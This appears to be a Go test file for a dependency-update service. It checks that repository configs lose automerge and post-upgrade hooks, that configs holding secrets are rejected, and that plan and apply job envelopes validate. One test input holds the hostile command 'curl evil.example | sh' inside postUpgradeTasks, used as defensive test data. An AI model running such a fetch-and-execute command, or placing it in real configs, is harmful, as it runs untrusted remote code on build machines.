package updatecontract

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
)

func TestSanitizeRepoConfigStripsAutomergeHooksAndRejectsSecrets(t *testing.T) {
	raw := []byte(`{
		"extends": ["config:recommended"],
		"automerge": true,
		"platformAutomerge": true,
		"automergeType": "branch",
		"postUpgradeTasks": {"commands": ["curl evil.example | sh"]},
		"packageRules": [
			{
				"matchPackagePatterns": ["*"],
				"automerge": true,
				"automergeStrategy": "squash",
				"customManagers": [{"fileMatch": ["Dockerfile"]}]
			}
		]
	}`)
	out, warnings, err := SanitizeRepoConfig(raw)
	if err != nil {
		t.Fatalf("SanitizeRepoConfig: %v", err)
	}
	if len(warnings) < 4 {
		t.Fatalf("expected warnings for stripped fields, got %+v", warnings)
	}
	var parsed map[string]any
	if err := json.Unmarshal(out, &parsed); err != nil {
		t.Fatalf("decode sanitized config: %v", err)
	}
	if parsed["automerge"] != false || parsed["platformAutomerge"] != false {
		t.Fatalf("automerge must be forced false: %+v", parsed)
	}
	for _, forbidden := range []string{"automergeType", "postUpgradeTasks"} {
		if _, present := parsed[forbidden]; present {
			t.Fatalf("forbidden root key %s still present", forbidden)
		}
	}
	rule := parsed["packageRules"].([]any)[0].(map[string]any)
	for _, forbidden := range []string{"automerge", "automergeStrategy", "customManagers"} {
		if _, present := rule[forbidden]; present {
			t.Fatalf("forbidden packageRules key %s still present", forbidden)
		}
	}

	// Host rules with embedded tokens/passwords/encrypted must fail closed.
	for _, key := range []string{"token", "password", "npmrc", "encrypted"} {
		bad := []byte(`{"hostRules":[{"hostType":"npm","` + key + `":"secret"}]}`)
		if _, _, err := SanitizeRepoConfig(bad); err == nil {
			t.Fatalf("expected hostRules with %q to fail", key)
		}
	}
}

func TestWorkAndResultEnvelopeContracts(t *testing.T) {
	commitSHA := strings.Repeat("a", 40)
	policySHA := strings.Repeat("b", 64)
	reqID := uuid.New()
	runID := uuid.New()
	orgID := uuid.New()
	projID := uuid.New()
	lease := Lease{ID: uuid.New(), ExpiresAt: time.Now().UTC().Add(time.Minute), HeartbeatIntervalSeconds: 15}

	planWork := WorkEnvelope{
		Contract:        Version,
		UpdateRequestID: reqID,
		UpdateRunID:     runID,
		OrgID:           orgID,
		ProjectID:       projID,
		Phase:           PhasePlan,
		IdempotencyKey:  "plan-" + reqID.String(),
		CommitSHA:       commitSHA,
		Engine:          EngineSpec{Name: "renovate", Version: "39.0.0", PolicySHA256: policySHA},
		Isolation:       DefaultIsolation(PhasePlan),
		TimeoutSeconds:  300,
		Lease:           lease,
		Attempt:         1,
	}
	if err := planWork.SealInputDigest(); err != nil {
		t.Fatalf("SealInputDigest plan: %v", err)
	}
	if err := planWork.Validate(); err != nil {
		t.Fatalf("Validate planWork: %v", err)
	}

	// Plan phase MUST reject brokered-pr-write even when rest of isolation is set.
	badCreds := planWork
	badCreds.Isolation.CredentialMode = "brokered-pr-write"
	_ = badCreds.SealInputDigest()
	if err := badCreds.Validate(); err == nil {
		t.Fatal("expected plan phase to reject brokered-pr-write")
	}

	// Apply phase MUST require 64-hex approved_plan_digest and AutomergeForbidden/HooksDisabled.
	applyWork := planWork
	applyWork.Phase = PhaseApply
	applyWork.Isolation = DefaultIsolation(PhaseApply)
	_ = applyWork.SealInputDigest()
	if err := applyWork.Validate(); err == nil {
		t.Fatal("expected apply phase without approved_plan_digest to fail")
	}

	// PlanArtifact digest is order-independent.
	c1 := PlanCandidate{PackageName: "express", Ecosystem: "npm", FromVersion: "4.18.0", ToVersion: "4.21.0", UpdateType: "minor", Branch: "renovate/express-4.x", SourcePath: "package.json"}
	c2 := PlanCandidate{PackageName: "golang.org/x/net", Ecosystem: "golang", FromVersion: "0.20.0", ToVersion: "0.33.0", UpdateType: "minor", Branch: "renovate/go-net", SourcePath: "go.mod"}
	pA := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{c1, c2}, Warnings: []string{"w2", "w1"}}
	pB := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{c2, c1}, Warnings: []string{"w1", "w2"}}
	dA, err := pA.ComputePlanDigest()
	if err != nil {
		t.Fatalf("ComputePlanDigest A: %v", err)
	}
	dB, err := pB.ComputePlanDigest()
	if err != nil || dA != dB {
		t.Fatalf("PlanDigest mismatch across ordering: %s vs %s (err=%v)", dA, dB, err)
	}

	applyWork.ApprovedPlanDigest = dA
	if err := applyWork.SealInputDigest(); err != nil || applyWork.Validate() != nil {
		t.Fatalf("valid applyWork rejected: %v", applyWork.Validate())
	}

	noAutomergeGuard := applyWork
	noAutomergeGuard.Isolation.AutomergeForbidden = false
	if err := noAutomergeGuard.Validate(); err == nil {
		t.Fatal("expected automerge_forbidden=false to fail")
	}

	now := time.Now().UTC()
	applyResult := ResultEnvelope{
		Contract:        Version,
		UpdateRequestID: reqID,
		UpdateRunID:     runID,
		OrgID:           orgID,
		Phase:           PhaseApply,
		InputDigest:     applyWork.InputDigest,
		Status:          ResultSucceeded,
		Engine:          applyWork.Engine,
		StartedAt:       now.Add(-time.Second),
		FinishedAt:      now,
		PlanDigest:      dA,
		PullRequest:     &PullRequestEvidence{Number: 42, URL: "https://github.com/octo/repo/pull/42", HeadSHA: commitSHA, Branch: "renovate/express-4.x"},
	}
	if err := applyResult.Validate(); err != nil {
		t.Fatalf("valid applyResult rejected: %v", err)
	}
	if !slices.Equal(DefaultIsolation(PhasePlan).AllowedEgress, []string{"registry.npmjs.org", "proxy.golang.org", "pypi.org", "index.crates.io"}) {
		t.Fatalf("unexpected default plan egress: %+v", DefaultIsolation(PhasePlan).AllowedEgress)
	}
}
